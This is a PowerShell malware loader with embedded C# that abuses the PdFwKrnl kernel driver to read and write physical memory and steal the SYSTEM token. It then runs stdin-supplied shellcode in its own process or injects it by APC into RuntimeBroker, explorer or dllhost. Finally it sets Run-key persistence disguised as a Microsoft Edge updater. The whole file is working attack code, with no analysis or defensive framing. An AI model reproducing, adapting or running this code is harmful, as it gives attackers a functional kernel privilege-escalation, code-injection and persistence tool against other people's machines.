$ErrorActionPreference = 'SilentlyContinue'
$cs = @'
using System;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;
using System.Diagnostics;

public static class Native {
  [StructLayout(LayoutKind.Sequential, Pack=1)] struct DIO { public ulong phys; public uint size; public uint value; }
  [StructLayout(LayoutKind.Sequential, Pack=1)] struct PIO { public uint size; public uint pad0; public ulong phys; public ulong src; public ulong wsrc; public ulong rdest; public ulong mapped; public uint len; public uint pad1; }
  [StructLayout(LayoutKind.Sequential, CharSet=CharSet.Unicode)] struct SI {
    public uint cb; public string lpReserved; public string lpDesktop; public string lpTitle;
    public uint dwX, dwY, dwXSize, dwYSize, dwXCountChars, dwYCountChars, dwFillAttribute, dwFlags;
    public ushort wShowWindow, cbReserved2; public IntPtr lpReserved2, hStdInput, hStdOutput, hStdError;
  }
  [StructLayout(LayoutKind.Sequential)] struct PI { public IntPtr hProcess; public IntPtr hThread; public uint dwProcessId; public uint dwThreadId; }
  delegate void PAPC(UIntPtr p);

  [DllImport("kernel32", CharSet=CharSet.Unicode, SetLastError=true)] static extern IntPtr CreateFileW(string n, uint a, uint s, IntPtr sa, uint d, uint f, IntPtr t);
  [DllImport("kernel32", SetLastError=true)] static extern bool DeviceIoControl(IntPtr h, uint c, ref PIO i, uint il, ref PIO o, uint ol, out uint r, IntPtr ov);
  [DllImport("kernel32", SetLastError=true)] static extern bool DeviceIoControl(IntPtr h, uint c, ref DIO i, uint il, ref DIO o, uint ol, out uint r, IntPtr ov);
  [DllImport("kernel32", SetLastError=true, CharSet=CharSet.Unicode)] static extern bool CreateProcessW(string app, string cmd, IntPtr pa, IntPtr ta, bool ih, uint fl, IntPtr env, string cwd, ref SI si, out PI pi);
  [DllImport("kernel32", SetLastError=true)] static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr a, UIntPtr s, uint t, uint p);
  [DllImport("kernel32", SetLastError=true)] static extern IntPtr VirtualAlloc(IntPtr a, UIntPtr s, uint t, uint p);
  [DllImport("kernel32", SetLastError=true)] static extern IntPtr CreateThread(IntPtr a, UIntPtr s, IntPtr start, IntPtr param, uint f, out uint id);
  [DllImport("kernel32", SetLastError=true)] static extern bool WriteProcessMemory(IntPtr h, IntPtr a, byte[] b, UIntPtr n, out UIntPtr w);
  [DllImport("kernel32", SetLastError=true)] static extern uint QueueUserAPC(PAPC f, IntPtr t, UIntPtr d);
  [DllImport("kernel32", SetLastError=true)] static extern uint ResumeThread(IntPtr t);
  [DllImport("kernel32", SetLastError=true)] static extern bool CloseHandle(IntPtr h);

  const uint IO_RDW = 0x80002000, IO_WRW = 0x80002004, IO_MAP = 0x8000201C, IO_WR = 0x80002020, IO_UNMAP = 0x80002024, IO_RD = 0x8000202C;
  static IntPtr dev = IntPtr.Zero;

  static bool Map(ulong pa, uint sz, out ulong m) {
    var r = new PIO(); r.size = sz; r.phys = pa; uint ret;
    bool ok = DeviceIoControl(dev, IO_MAP, ref r, 0x38, ref r, 0x38, out ret, IntPtr.Zero);
    m = r.mapped; return ok && m != 0;
  }
  static void Unmap(ulong m, uint sz) {
    var r = new PIO(); r.size = sz; r.mapped = m; uint ret;
    DeviceIoControl(dev, IO_UNMAP, ref r, 0x38, ref r, 0x38, out ret, IntPtr.Zero);
  }
  static bool ReadPhys(ulong pa, byte[] dst, uint len) {
    uint total = 0;
    while (total < len) {
      uint ch = Math.Min(len - total, 0x100000u); ulong m;
      while (ch >= 0x1000 && !Map(pa, ch, out m)) ch >>= 1;
      if (ch < 0x1000 || m == 0) return false;
      var h = GCHandle.Alloc(dst, GCHandleType.Pinned);
      var r = new PIO(); r.rdest = (ulong)h.AddrOfPinnedObject().ToInt64() + total; r.mapped = m; r.len = ch;
      uint ret; bool ok = DeviceIoControl(dev, IO_RD, ref r, 0x38, ref r, 0x38, out ret, IntPtr.Zero);
      h.Free(); Unmap(m, ch);
      if (!ok) return false;
      total += ch; pa += ch;
    }
    return true;
  }
  static bool WritePhys(ulong pa, byte[] src, uint len) {
    uint total = 0;
    while (total < len) {
      uint ch = Math.Min(len - total, 0x100000u); ulong m;
      while (ch >= 0x1000 && !Map(pa, ch, out m)) ch >>= 1;
      if (ch < 0x1000 || m == 0) return false;
      var h = GCHandle.Alloc(src, GCHandleType.Pinned);
      var r = new PIO(); r.wsrc = (ulong)h.AddrOfPinnedObject().ToInt64() + total; r.mapped = m; r.len = ch;
      uint ret; bool ok = DeviceIoControl(dev, IO_WR, ref r, 0x38, ref r, 0x38, out ret, IntPtr.Zero);
      h.Free(); Unmap(m, ch);
      if (!ok) return false;
      total += ch; pa += ch;
    }
    return true;
  }
  static bool RDw(ulong pa, out uint v) {
    var r = new DIO(); r.phys = pa; r.size = 4; uint ret;
    bool ok = DeviceIoControl(dev, IO_RDW, ref r, 0x10, ref r, 0x10, out ret, IntPtr.Zero);
    v = (uint)(r.phys & 0xffffffff); return ok;
  }
  static bool WRw(ulong pa, uint v) {
    var r = new DIO(); r.phys = pa; r.size = 4; r.value = v; uint ret;
    return DeviceIoControl(dev, IO_WRW, ref r, 0x10, ref r, 0x10, out ret, IntPtr.Zero);
  }
  static bool RQ(ulong pa, out ulong v) {
    uint lo, hi; v = 0;
    if (!RDw(pa, out lo)) return false;
    if (!RDw(pa + 4, out hi)) return false;
    v = ((ulong)hi << 32) | lo; return true;
  }
  static bool WQ(ulong pa, ulong v) {
    if (!WRw(pa, (uint)(v & 0xffffffff))) return false;
    return WRw(pa + 4, (uint)(v >> 32));
  }
  static bool Ker(ulong p) { return (p >> 48) == 0xFFFF; }
  static bool Printable(byte[] b, int off) {
    bool any = false;
    for (int i = 0; i < 15; i++) {
      byte c = b[off + i]; if (c == 0) return any;
      if (c < 0x20 || c > 0x7e) return false;
      any = true;
    }
    return true;
  }
  static ulong[] Scan(uint[] pids, int pidOff, int tokOff, int imgOff) {
    var res = new ulong[pids.Length]; int found = 0;
    var b = new byte[0x100000];
    for (ulong pa = 0x100000; pa < 0x100000000UL; pa += 0x100000) {
      if (!ReadPhys(pa, b, 0x100000)) continue;
      for (int off = 0; off + 0x800 <= 0x100000; off += 0x10) {
        uint v = BitConverter.ToUInt32(b, off + pidOff);
        int idx = Array.IndexOf(pids, v); if (idx < 0 || res[idx] != 0) continue;
        ulong t = BitConverter.ToUInt64(b, off + tokOff); if (!Ker(t)) continue;
        if (!Printable(b, off + imgOff)) continue;
        res[idx] = pa + (ulong)off; found++;
        if (found == pids.Length) return res;
      }
    }
    return res;
  }
  static bool Open() {
    dev = CreateFileW("\\\\.\\PdFwKrnl", 0xC0000000, 0, IntPtr.Zero, 3, 0x80, IntPtr.Zero);
    return dev != new IntPtr(-1);
  }
  static void Close() { if (dev != IntPtr.Zero && dev != new IntPtr(-1)) CloseHandle(dev); dev = IntPtr.Zero; }

  static void Hard() {
    if (!Open()) return;
    int bld = Environment.OSVersion.Version.Build;
    int pidOff = 0x440, tokOff = 0x4b8, imgOff = 0x5a8;
    if (bld >= 26100) { pidOff = 0x1d0; tokOff = 0x248; imgOff = 0x338; }
    uint me = (uint)Process.GetCurrentProcess().Id;
    var res = Scan(new uint[] { me, 4 }, pidOff, tokOff, imgOff);
    ulong my = res[0], sys = res[1];
    if (my != 0 && sys != 0) {
      ulong st;
      if (RQ(sys + (ulong)tokOff, out st) && Ker(st)) WQ(my + (ulong)tokOff, st);
    }
    Close();
  }
  static bool Host(string host, byte[] sc) {
    var si = new SI(); si.cb = (uint)Marshal.SizeOf(typeof(SI));
    uint flags = 0x4 | 0x08000000 | 0x01000000; PI pi;
    if (!CreateProcessW(host, null, IntPtr.Zero, IntPtr.Zero, false, flags, IntPtr.Zero, null, ref si, out pi)) {
      flags = 0x4 | 0x08000000;
      if (!CreateProcessW(host, null, IntPtr.Zero, IntPtr.Zero, false, flags, IntPtr.Zero, null, ref si, out pi)) return false;
    }
    IntPtr mem = VirtualAllocEx(pi.hProcess, IntPtr.Zero, (UIntPtr)sc.Length, 0x3000, 0x40);
    if (mem == IntPtr.Zero) { CloseHandle(pi.hProcess); CloseHandle(pi.hThread); return false; }
    UIntPtr wrote;
    WriteProcessMemory(pi.hProcess, mem, sc, (UIntPtr)sc.Length, out wrote);
    var d = (PAPC)Marshal.GetDelegateForFunctionPointer(mem, typeof(PAPC));
    QueueUserAPC(d, pi.hThread, UIntPtr.Zero);
    ResumeThread(pi.hThread);
    CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
    return true;
  }
  static bool Inj(byte[] sc) {
    string sys = Environment.SystemDirectory;
    if (Host(sys + "\\RuntimeBroker.exe", sc)) return true;
    if (Host(sys + "\\explorer.exe", sc)) return true;
    return Host(sys + "\\dllhost.exe", sc);
  }
  static bool Self(byte[] sc) {
    IntPtr mem = VirtualAlloc(IntPtr.Zero, (UIntPtr)sc.Length, 0x3000, 0x40);
    if (mem == IntPtr.Zero) return false;
    Marshal.Copy(sc, 0, mem, sc.Length);
    uint id;
    IntPtr th = CreateThread(IntPtr.Zero, UIntPtr.Zero, mem, IntPtr.Zero, 0, out id);
    return th != IntPtr.Zero;
  }
  public static bool Run(byte[] sc) {
    try { Hard(); } catch {}
    try { if (Self(sc)) return true; } catch {}
    try { return Inj(sc); } catch { return false; }
  }
}
'@
$ok = $false
try {
  Add-Type -TypeDefinition $cs -Language CSharp
  $in = [Console]::OpenStandardInput()
  $ms = New-Object System.IO.MemoryStream
  $in.CopyTo($ms)
  $ok = [Native]::Run($ms.ToArray())
} catch {}
if ($ok) {
  try {
    $dir = Join-Path $env:LOCALAPPDATA "Arcane"
    New-Item -ItemType Directory -Force -Path $dir | Out-Null
    Set-Content -Path (Join-Path $dir "w.flag") -Value "1" -Force
  } catch {}
}
& "$env:SystemRoot\System32\sc.exe" delete MsEdgeUpdate | Out-Null

# persistence
try {
  $runKey = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
  New-Item -Path $runKey -Force | Out-Null
  $exe = Join-Path $env:LOCALAPPDATA "Arcane\Arcane.exe"
  New-ItemProperty -Path $runKey -Name "MicrosoftEdgeUpdate" -Value ("`"" + $exe + "`"") -PropertyType String -Force | Out-Null
} catch {}
if ($ok) { Start-Sleep -Seconds 600 }
